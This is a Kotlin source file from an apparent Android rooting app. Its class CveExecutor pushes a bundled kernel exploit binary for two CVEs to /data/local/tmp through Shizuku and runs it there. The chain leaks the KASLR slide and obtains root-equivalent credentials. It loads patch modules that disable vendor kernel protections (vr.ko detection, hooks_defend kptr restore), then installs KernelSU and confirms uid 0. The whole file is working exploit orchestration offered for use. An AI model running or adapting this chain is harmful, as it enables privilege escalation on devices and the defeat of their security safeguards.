package com.uarelevate.app.elevate

import com.uarelevate.app.boot.Bin
import com.uarelevate.app.boot.ByteSearch
import com.uarelevate.app.boot.BtfParser
import com.uarelevate.app.boot.KallsymsParser
import com.uarelevate.app.boot.BootImage
import com.uarelevate.app.boot.BootImageLoader
import com.uarelevate.app.boot.VendorBootParser

import android.content.Context
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext
import java.io.BufferedOutputStream
import java.io.File
import java.io.FileOutputStream
import java.time.LocalDateTime
import java.time.format.DateTimeFormatter
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/**
 * Pushes the prebuilt exploit to `/data/local/tmp`, starts it as shell and
 * streams its log file.
 */
class CveExecutor(private val context: Context) {

    /** Serializes the runtime-directory wipe against export/snapshot reads. */
    private val runtimeLock = Mutex()

    /** Extra device-side artifacts included in the export when present. */
    private val runtimeArtifacts = listOf(
        "ksu.out" to "/data/local/tmp/cve99491.ksu.out",
        "vr-patch-ok.txt" to "/data/local/tmp/vr_patch_ok",
        "pstore-prestatus.txt" to "/data/local/tmp/pstore/cve99491.prestatus",
        "pstore-caps.txt" to "/data/local/tmp/pstore/cve99491.caps",
    )

    data class LibInfo(
        val available: Boolean = false,
        val path: String? = null,
        val size: Long = 0,
    )

    data class Session(
        val logPath: String,
        val binPath: String,
        val profilePath: String,
        val vrpatchPath: String = "",
        val hdpatchPath: String = "",
        val scheme: CveScheme = CveScheme.DEFAULT,
        /** 99235 引擎二进制与它自己的 profile（仅 CVE_99235 使用）。 */
        val enginePath: String = "",
        val engineProfilePath: String = "",
    )

    /**
     * 加载结果；rootOk 为 true 表示模块加载后 su 实际可用。
     * ksudReady 表示 KernelSU 用户态（/data/adb/ksud）是否已由管理器释放，
     * null 表示 shell 无权遍历 /data/adb、无法判断。
     */
    data class Verification(
        val moduleLive: Boolean?,
        val rootOk: Boolean?,
        val detail: String,
        val ksudReady: Boolean? = null,
    )

    /**
     * One universal payload, shipped as an asset: kernel constants are supplied
     * at run time by the profile file the app writes next to it.  It is pushed
     * to /data/local/tmp and exec'd from there, exactly like the 99235 engine,
     * so both schemes behave the same.
     */
    private fun payloadBytes(): ByteArray? =
        runCatching {
            context.assets.open(CveAssets.PAYLOAD_99491).use { it.readBytes() }
        }.getOrNull()

    suspend fun inspect(): LibInfo = withContext(Dispatchers.IO) {
        val bytes = payloadBytes() ?: return@withContext LibInfo()
        LibInfo(available = true, path = CveAssets.PAYLOAD_99491, size = bytes.size.toLong())
    }

    suspend fun prepare(
        constants: CveConstants,
        profileAsset: String? = null,
        profileFile: File? = null,
        scheme: CveScheme = CveScheme.DEFAULT,
        onLog: (String) -> Unit,
    ): Session =
        withContext(Dispatchers.IO) {
            if (constants.release.isBlank()) {
                throw IllegalStateException("profile has no release")
            }
            val bytes = payloadBytes()
                ?: throw IllegalStateException("bundled exploit ${CveAssets.PAYLOAD_99491} is missing")
            // Push profile bytes directly when the file already exists:
            // built-in assets and saved profiles are already the exact JSON the
            // payload parses, so no 35k-line re-serialization is needed.
            // Only freshly analyzed constants go through toProfileJson().
            val profile = (profileFile?.takeIf { it.isFile }?.let { f ->
                runCatching { f.readBytes() }.getOrNull()
            }) ?: (profileAsset?.let { asset ->
                runCatching { context.assets.open(asset).use { it.readBytes() } }.getOrNull()
            }) ?: constants.toProfileJson().toByteArray(Charsets.UTF_8)
            // 每次运行使用独立文件名：历史遗留的 root 属主文件无法被 shell
            // 覆盖（/data/local/tmp 有 sticky 位），会让 cat 立刻失败并导致 EPIPE。
            val stamp = System.currentTimeMillis()
            val bin = "$REMOTE_BIN-$stamp"
            val conf = "$REMOTE_PROFILE-$stamp"
            val log = "$REMOTE_LOG-$stamp"
            val pushed = try {
                ShizukuShell.exec(
                    "cat > $bin && chmod 755 $bin && echo ok",
                    stdin = bytes,
                    timeoutMs = 120_000L,
                )
            } catch (e: Exception) {
                throw IllegalStateException("push failed: ${e.message} (Shizuku 会话可能已失效，请重启 Shizuku)", e)
            }
            if (pushed.code != 0 || !pushed.stdout.contains("ok")) {
                throw IllegalStateException("failed to push exploit: ${pushed.output}")
            }
            val confPushed = try {
                ShizukuShell.exec(
                    "cat > $conf && chmod 644 $conf && echo ok",
                    stdin = profile,
                    timeoutMs = 60_000L,
                )
            } catch (e: Exception) {
                throw IllegalStateException("profile push failed: ${e.message}", e)
            }
            if (confPushed.code != 0 || !confPushed.stdout.contains("ok")) {
                throw IllegalStateException("failed to push profile: ${confPushed.output}")
            }
            onLog("[push] $bin (${bytes.size} bytes)")
            onLog("[push] $conf (${profile.size} bytes, release ${constants.release})")
            // The official ksud late-load extracts the KMI module embedded in
            // the manager's own binary, so nothing extra is pushed.
            // vrpatch.ko neutralises vr.ko's detect() before the module load;
            // it is optional, so a missing asset just leaves the stage off.
            val vr = "$REMOTE_VRPATCH-$stamp"
            val vrPushed = pushVrPatch(vr, onLog)
            // hdpatch.ko is the same patch module renamed at build time; it
            // targets hooks_defend's kptr restore store instead of vr.
            // 5.10 的 profile 没有 restore-store 偏移，payload 会整体关闭该
            // 阶段，因此不推送 hdpatch。
            val hd = "$REMOTE_HDPATCH-$stamp"
            val hdAsset = when {
                constants.release.startsWith("5.10") -> {
                    onLog("[hd] hdpatch not needed for 5.10, stage off")
                    null
                }
                else -> CveAssets.HDPATCH_5_15
            }
            val hdPushed = hdAsset?.let {
                pushModule(it, hd, it.substringAfterLast('/'), "[hd]", onLog)
            } ?: false
            // 99235 只负责提权：它的引擎与自己的 link profile 一起推送，
            // KernelSU 的加载仍然交给上面这份统一 payload。
            val engine = if (scheme == CveScheme.CVE_99235) {
                pushEngine(constants, stamp, onLog)
            } else {
                null
            }
            Session(
                log,
                bin,
                conf,
                if (vrPushed) vr else "",
                if (hdPushed) hd else "",
                scheme,
                engine?.first.orEmpty(),
                engine?.second.orEmpty(),
            )
        }

    /**
     * 推送 99235 引擎（静态 aarch64）与它自己的 link profile。profile 由同一
     * 份 `<release>.json` 里的 `ek99235` 组渲染而来，链接时地址由设备上的
     * `mkprofile auto` 加上本次开机的 slide。
     */
    private suspend fun pushEngine(
        constants: CveConstants,
        stamp: Long,
        onLog: (String) -> Unit,
    ): Pair<String, String> {
        val engineAsset = if (constants.release.startsWith("5.10")) {
            CveAssets.ENGINE_99235_510
        } else {
            CveAssets.ENGINE_99235_515
        }
        val engine = runCatching {
            context.assets.open(engineAsset).use { it.readBytes() }
        }.getOrNull() ?: throw IllegalStateException("bundled ${engineAsset} is missing")
        val profile = (constants.engine ?: throw IllegalStateException(
            "profile ${constants.release} 没有 ek99235 数据，该内核只能用 99491 方案",
        )).toProfileText(constants.release).toByteArray(Charsets.UTF_8)
        val remoteEngine = "$REMOTE_ENGINE-$stamp"
        val remoteProfile = "$REMOTE_ENGINE_PROFILE-$stamp"
        val pushed = runCatching {
            ShizukuShell.exec(
                "cat > $remoteEngine && chmod 755 $remoteEngine && echo ok",
                stdin = engine,
                timeoutMs = 120_000L,
            )
        }.getOrNull()
        if (pushed == null || pushed.code != 0 || !pushed.stdout.contains("ok")) {
            throw IllegalStateException("failed to push CVE-2026-99235 engine")
        }
        val profilePushed = runCatching {
            ShizukuShell.exec(
                "cat > $remoteProfile && chmod 644 $remoteProfile && echo ok",
                stdin = profile,
                timeoutMs = 60_000L,
            )
        }.getOrNull()
        if (profilePushed == null || profilePushed.code != 0 ||
            !profilePushed.stdout.contains("ok")
        ) {
            throw IllegalStateException("failed to push CVE-2026-99235 profile")
        }
        onLog("[push] $remoteEngine (${engine.size} bytes, ${engineAsset.substringAfterLast('/')})")
        onLog("[push] $remoteProfile (${profile.size} bytes, ek99235 link profile)")
        return remoteEngine to remoteProfile
    }

    /**
     * Pushes the optional `vrpatch.ko`. The payload relinks it and loads it
     * with finit_module after the exploit reaches its permissive window. A
     * missing asset only disables the vr stage.
     */
    private suspend fun pushVrPatch(
        remote: String,
        onLog: (String) -> Unit,
    ): Boolean {
        val module = runCatching {
            context.assets.open(VRPATCH_ASSET).use { it.readBytes() }
        }.getOrNull()
        if (module == null) {
            onLog("[vr] vrpatch.ko not bundled, vr stage off")
            return false
        }
        // Push the image untouched: the payload stamps the profile's exact
        // vermagic into it in memory, so no pre-exploit root is needed and a
        // shell-owned file never has to be rewritten from the fake-cred task.
        val pushed = runCatching {
            ShizukuShell.exec(
                "cat > $remote && chmod 644 $remote && echo ok",
                stdin = module,
                timeoutMs = 60_000L,
            )
        }.getOrNull()
        if (pushed == null || pushed.code != 0 || !pushed.stdout.contains("ok")) {
            onLog("[vr] vrpatch push failed, stage off")
            return false
        }
        onLog("[push] $remote (${module.size} bytes, vrpatch.ko)")
        return true
    }

    /** Pushes an optional helper module; a missing asset only disables it. */
    private suspend fun pushModule(
        asset: String,
        remote: String,
        label: String,
        tag: String,
        onLog: (String) -> Unit,
    ): Boolean {
        val module = runCatching {
            context.assets.open(asset).use { it.readBytes() }
        }.getOrNull()
        if (module == null) {
            onLog("$tag $label not bundled, stage off")
            return false
        }
        val pushed = runCatching {
            ShizukuShell.exec(
                "cat > $remote && chmod 644 $remote && echo ok",
                stdin = module,
                timeoutMs = 60_000L,
            )
        }.getOrNull()
        if (pushed == null || pushed.code != 0 || !pushed.stdout.contains("ok")) {
            onLog("$tag $label push failed, stage off")
            return false
        }
        onLog("[push] $remote (${module.size} bytes, $label)")
        return true
    }

    /**
     * Wipes every file the payload may have left in /data/local/tmp. Called
     * before the new binary is pushed and before the app log sink is opened.
     */
    suspend fun resetRuntimeDir(): String = runtimeLock.withLock {
        val script = "cd /data/local/tmp 2>/dev/null || exit 0; " +
            // 一次 ps 取出所有 cmdline，避免逐进程 fork tr：设备上有一千多个
            // 进程时后者需要 20 秒左右。dmesg 镜像会 fork 并脱离本次运行，
            // 只杀 payload 路径（含连字符，和日志文件名不冲突）。
            "ps -A -o PID,ARGS 2>/dev/null | while read pid args; do " +
            "[ \"\$pid\" = \"\$\$\" ] && continue; " +
            "case \"\$args\" in *\"/data/local/tmp/cve99491-\"*|*\"/data/local/tmp/ek99235-\"*) " +
            "kill -9 \"\$pid\" 2>/dev/null;; esac; done; " +
            "n=0; " +
            "for f in cve99491-* cve99491.log-* cve99491.app-* cve99491.profile-* " +
            "cve99491.ko-* cve99491.vrpatch-* cve99491.ksu.out ek99235-* ek99235.profile* " +
            "go.flag ksud-late kptr_restrict2 ksu.cfg vr_patch_ok; do " +
            "[ -e \"\$f\" ] && rm -rf \"\$f\" && n=\$((n + 1)); done; " +
            // ksu.out is created with fsuid 0; a sticky /data/local/tmp may
            // prevent shell from unlinking it, but 0666 still allows truncate.
            "if [ -e cve99491.ksu.out ]; then : > cve99491.ksu.out 2>/dev/null && " +
            "n=\$((n + 1)); fi; " +
            "[ -d pstore ] && rm -rf pstore && n=\$((n + 1)); echo cleaned=\$n"
        val result = runCatching {
            ShizukuShell.exec(script, timeoutMs = 30_000L)
        }.getOrNull() ?: return@withLock "skipped: Shizuku unavailable"
        val count = Regex("cleaned=(\\d+)").find(result.stdout)
            ?.groupValues?.get(1) ?: "0"
        "removed $count stale runtime file(s)"
    }

    /** Packs the live /data/local/tmp logs into a cache zip for sharing. */
    suspend fun exportRuntimeLogs(meta: String): File? = withContext(Dispatchers.IO) {
        runtimeLock.withLock { exportRuntimeLogsLocked(meta) }
    }

    private suspend fun exportRuntimeLogsLocked(meta: String): File? {
        val exports = File(context.cacheDir, "exports").apply { mkdirs() }
        exports.listFiles()
            ?.sortedByDescending { it.lastModified() }
            ?.drop(2)
            ?.forEach { runCatching { it.delete() } }
        val stamp = LocalDateTime.now().format(DateTimeFormatter.ofPattern("yyyyMMdd-HHmmss"))
        val out = File(exports, "cve99491-log-$stamp.zip")
        var hasLog = false
        val ok = runCatching {
            ZipOutputStream(BufferedOutputStream(FileOutputStream(out))).use { zos ->
                fun add(name: String, text: String?) {
                    if (text == null) return
                    zos.putNextEntry(ZipEntry(name))
                    zos.write(text.toByteArray(Charsets.UTF_8))
                    zos.closeEntry()
                }
                fun addLog(name: String, text: String?) {
                    if (text == null) return
                    hasLog = true
                    add(name, text)
                }
                add("meta.txt", meta)
                addLog("app.log", newestRemote("/data/local/tmp/cve99491.app-*.log")?.let { readRemote(it) })
                addLog("payload-remote.log", newestRemote("/data/local/tmp/cve99491.log-*")?.let { readRemote(it) })
                runtimeArtifacts.forEach { (name, path) -> addLog(name, readRemote(path)) }
            }
        }.isSuccess
        if (!ok || !hasLog) {
            runCatching { out.delete() }
            return null
        }
        return out
    }

    /** Newest app + payload + loader logs, used to repopulate the UI. */
    suspend fun snapshotRuntimeLogs(): String? = withContext(Dispatchers.IO) {
        runtimeLock.withLock {
            val app = newestRemote("/data/local/tmp/cve99491.app-*.log")?.let { readRemote(it) }
            val payload = newestRemote("/data/local/tmp/cve99491.log-*")?.let { readRemote(it) }
            val ksu = readRemote("/data/local/tmp/cve99491.ksu.out")
            if (app == null && payload == null && ksu == null) return@withLock null
            buildString {
                if (app != null) {
                    appendLine("===== app log =====")
                    appendLine(app.trimEnd())
                }
                if (payload != null) {
                    appendLine("===== payload log =====")
                    appendLine(payload.trimEnd())
                }
                if (ksu != null) {
                    appendLine("===== ksu.out =====")
                    appendLine(ksu.trimEnd())
                }
            }
        }
    }

    private suspend fun readRemote(path: String): String? {
        val result = runCatching {
            ShizukuShell.exec("cat $path 2>/dev/null", timeoutMs = 20_000L)
        }.getOrNull() ?: return null
        return if (result.code == 0 && result.stdout.isNotEmpty()) result.stdout else null
    }

    private suspend fun newestRemote(glob: String): String? {
        val result = runCatching {
            ShizukuShell.exec("ls -t $glob 2>/dev/null | head -n 1", timeoutMs = 20_000L)
        }.getOrNull() ?: return null
        return result.stdout.trim().takeIf { it.isNotEmpty() }
    }

    /**
     * 执行前的负载闸门：每秒读一次 1 分钟负载，低于 [limit] 才继续；
     * 读不到 /proc/loadavg 时直接放行，避免无限等待。
     */
    private suspend fun waitForLoad(limit: Int, onLog: (String) -> Unit) {
        onLog("[load] wait until 1min load < $limit")
        while (true) {
            val result = runCatching {
                ShizukuShell.exec("cut -d' ' -f1 /proc/loadavg", timeoutMs = 15_000L)
            }.getOrNull()
            val load = result?.stdout?.trim()?.toDoubleOrNull()
            if (load == null) {
                onLog("[load] /proc/loadavg unreadable, continue")
                return
            }
            if (load < limit) {
                onLog("[load] 1min=$load < $limit, continue")
                return
            }
            onLog("[load] 1min=$load >= $limit, waiting")
            delay(1_000L)
        }
    }

    suspend fun execute(
        session: Session,
        kmi: CveKmi,
        manager: CveManager = CveManager.DEFAULT,
        loadLimit: Int = 15,
        timeoutMs: Long = 15 * 60_000L,
        onLog: (String) -> Unit = {},
    ): ShizukuShell.Result {
        waitForLoad(loadLimit, onLog)
        if (session.scheme == CveScheme.CVE_99235) {
            return executeHandover(session, kmi, manager, timeoutMs, onLog)
        }
        // The manager package decides which installed APK supplies ksud; the
        // KMI selects the module embedded in that ksud.
        val target = "CVE99491_KMI=${kmi.value} "
        val managerEnv = "CVE99491_MANAGER=${manager.packageName} " +
            "KO_NAME=${manager.moduleName} "
        val command = "${vrEnv(session)}$managerEnv${target}CVE99491_PROFILE=${session.profilePath} exec ${session.binPath} > ${session.logPath} 2>&1"
        onLog("[cmd] $command")
        return ShizukuShell.exec(command, timeoutMs = timeoutMs)
    }

    /**
     * 99235 方案：先让引擎自己泄漏本次开机的 KASLR slide 并写出绝对地址
     * profile，再用它的 `exec` 模式拿到 root 等价凭据 + permissive 窗口，
     * 然后由它把控制权交给统一 payload 的 `ksu` 入口加载 KernelSU。
     *
     * `exec` 模式的父进程会一直 sleep 以保住凭据，所以内层命令在 loader
     * 退出后主动结束它，本次 shell 命令才会返回。
     */
    private suspend fun executeHandover(
        session: Session,
        kmi: CveKmi,
        manager: CveManager,
        timeoutMs: Long,
        onLog: (String) -> Unit,
    ): ShizukuShell.Result {
        val engineProfile = session.engineProfilePath
        val leak = "EK_PROFILE=$engineProfile ${session.enginePath} mkprofile auto"
        onLog("[cmd] $leak")
        val leakResult = ShizukuShell.exec("$leak 2>&1", timeoutMs = 180_000L)
        leakResult.output.lineSequence()
            .filter { it.isNotBlank() }
            .forEach { onLog("[99235] $it") }
        val slide = SLIDE.find(leakResult.output)?.groupValues?.get(1)
            ?: throw IllegalStateException(
                "99235 slide leak failed: ${leakResult.output.take(400)}",
            )
        // 内层命令由引擎的 sh -c 执行：环境变量写成内联赋值，
        // $PPID 就是引擎进程，loader 结束后把它收掉。
        val loader = vrEnv(session) +
            "CVE99491_MANAGER=${manager.packageName} KO_NAME=${manager.moduleName} " +
            "CVE99491_KMI=${kmi.value} CVE99491_SLIDE=$slide " +
            "CVE99491_PROFILE=${session.profilePath} ${session.binPath} ksu" +
            "; rc=\$?; echo loader rc=\$rc; kill -9 \$PPID; exit \$rc"
        // 引擎进程会被内层命令 SIGKILL，外层 shell 因此报告 137；把它收成 0，
        // 成功与否交给 /proc/modules 与 su 的二次验证判断。
        val command = "EK_PROFILE=$engineProfile ${session.enginePath} exec " +
            "'$loader' > ${session.logPath} 2>&1 ; true"
        onLog("[cmd] $command")
        return ShizukuShell.exec(command, timeoutMs = timeoutMs)
    }

    private fun vrEnv(session: Session): String {
        val vr = if (session.vrpatchPath.isNotBlank()) {
            "CVE99491_VRPATCH=${session.vrpatchPath} "
        } else {
            ""
        }
        val hd = if (session.hdpatchPath.isNotBlank()) {
            "CVE99491_HDPATCH=${session.hdpatchPath} "
        } else {
            ""
        }
        return vr + hd
    }

    /** True when the manager's module is loaded; null when the shell check failed. */
    suspend fun isKernelSuLive(
        manager: CveManager = CveManager.DEFAULT,
    ): Boolean? = withContext(Dispatchers.IO) {
        runCatching {
            val result = ShizukuShell.exec(
                "grep -c ${manager.moduleName} /proc/modules 2>/dev/null || true",
                timeoutMs = 15_000L,
            )
            (result.stdout.trim().toIntOrNull() ?: 0) > 0
        }.getOrNull()
    }

    /**
     * 探测 KernelSU 用户态（`/data/adb/ksud`）是否已释放。`/data/adb` 通常是
     * root 0700，shell 可能无权遍历：遇到 Permission denied 返回 null（未知），
     * 由调用方决定是否拉起管理器后重试。
     */
    suspend fun isKsudReady(): Boolean? = withContext(Dispatchers.IO) {
        runCatching {
            val result = ShizukuShell.exec(
                "ls -d /data/adb/ksud /data/adb/ksu/bin/ksud 2>&1",
                timeoutMs = 10_000L,
            )
            when {
                result.code == 0 -> true
                result.output.contains("Permission denied", ignoreCase = true) -> null
                else -> false
            }
        }.getOrNull()
    }

    /**
     * 二次验证：/proc/modules 只能证明模块已加载，这里再以 shell 身份实际执行
     * `su -c id`（失败时回退 `/system/bin/su`），确认 KernelSU 的用户态 su
     * 已经可用（uid=0）。`/data/adb/ksu/bin/su` 对 shell 不可访问，故不使用。
     */
    suspend fun verifyKernelSu(
        manager: CveManager = CveManager.DEFAULT,
    ): Verification {
        val live = isKernelSuLive(manager)
        if (live != true) {
            return Verification(
                moduleLive = live,
                rootOk = null,
                detail = if (live == false) {
                    "${manager.moduleName} missing from /proc/modules"
                } else {
                    "shell check for /proc/modules failed"
                },
            )
        }
        val ksudReady = isKsudReady()
        return withContext(Dispatchers.IO) {
            val commands = buildList {
                add("su -c id")
                add("/system/bin/su -c id")
            }
            var last = ""
            for (cmd in commands) {
                val result = runCatching {
                    ShizukuShell.exec("$cmd 2>&1", timeoutMs = 10_000L)
                }.getOrNull() ?: continue
                last = result.output
                if (result.code == 0 && result.output.contains("uid=0")) {
                    return@withContext Verification(
                        moduleLive = true,
                        rootOk = true,
                        detail = result.output.lineSequence().firstOrNull().orEmpty(),
                        ksudReady = ksudReady,
                    )
                }
            }
            Verification(
                moduleLive = true,
                rootOk = false,
                detail = last.ifBlank { "su produced no output" },
                ksudReady = ksudReady,
            )
        }
    }

    /**
     * 模块已加载但用户态尚未初始化时的轮询验证：管理器首次启动会释放
     * `/data/adb/ksud`，之后 su 才可用，这里按固定间隔重试直到成功或超时。
     */
    suspend fun awaitRoot(
        manager: CveManager = CveManager.DEFAULT,
        attempts: Int = 10,
        intervalMs: Long = 1_500L,
    ): Verification {
        var last = verifyKernelSu(manager)
        repeat(attempts) {
            if (last.rootOk == true) return last
            delay(intervalMs)
            last = verifyKernelSu(manager)
        }
        return last
    }

    /**
     * Streams new lines of [session]'s log until the exploit prints its final
     * marker or [isActive] turns false.
     */
    suspend fun follow(
        session: Session,
        isActive: () -> Boolean,
        onLine: (String) -> Unit,
    ) = withContext(Dispatchers.IO) {
        var nextLine = 1
        var reachedEnd = false
        while (true) {
            val result = runCatching {
                ShizukuShell.exec(
                    "tail -n +$nextLine ${session.logPath} 2>/dev/null",
                    timeoutMs = 20_000L,
                )
            }.getOrNull()
            val text = result?.stdout.orEmpty()
            var finished = false
            if (text.isNotEmpty()) {
                val activeNow = isActive()
                val pieces = text.split('\n')
                // A trailing newline produces one empty piece; while the
                // process is alive the last piece may still be growing.
                val complete = when {
                    text.endsWith("\n") -> pieces.size - 1
                    activeNow -> pieces.size - 1
                    else -> pieces.size
                }
                for (i in 0 until complete) {
                    val line = pieces[i]
                    nextLine += 1
                    if (line.isNotEmpty()) onLine(line)
                    if (line.trimEnd() == "[+] done") {
                        finished = true
                        break
                    }
                }
            }
            if (finished) return@withContext
            if (!isActive()) {
                // Read once more after the process exits so the final lines
                // (possibly without a trailing newline) are not dropped.
                if (!reachedEnd) {
                    reachedEnd = true
                    continue
                }
                return@withContext
            }
            delay(500L)
        }
    }

    companion object {
        private const val VRPATCH_ASSET = CveAssets.VRPATCH
        private const val REMOTE_BIN = "/data/local/tmp/cve99491"
        private const val REMOTE_PROFILE = "/data/local/tmp/cve99491.profile"
        private const val REMOTE_LOG = "/data/local/tmp/cve99491.log"
        private const val REMOTE_VRPATCH = "/data/local/tmp/cve99491.vrpatch"
        private const val REMOTE_HDPATCH = "/data/local/tmp/cve99491.hdpatch"
        private const val REMOTE_ENGINE = "/data/local/tmp/ek99235"
        private const val REMOTE_ENGINE_PROFILE = "/data/local/tmp/ek99235.profile"
        private val SLIDE = Regex("slide=(0x[0-9a-fA-F]+)")
    }
}
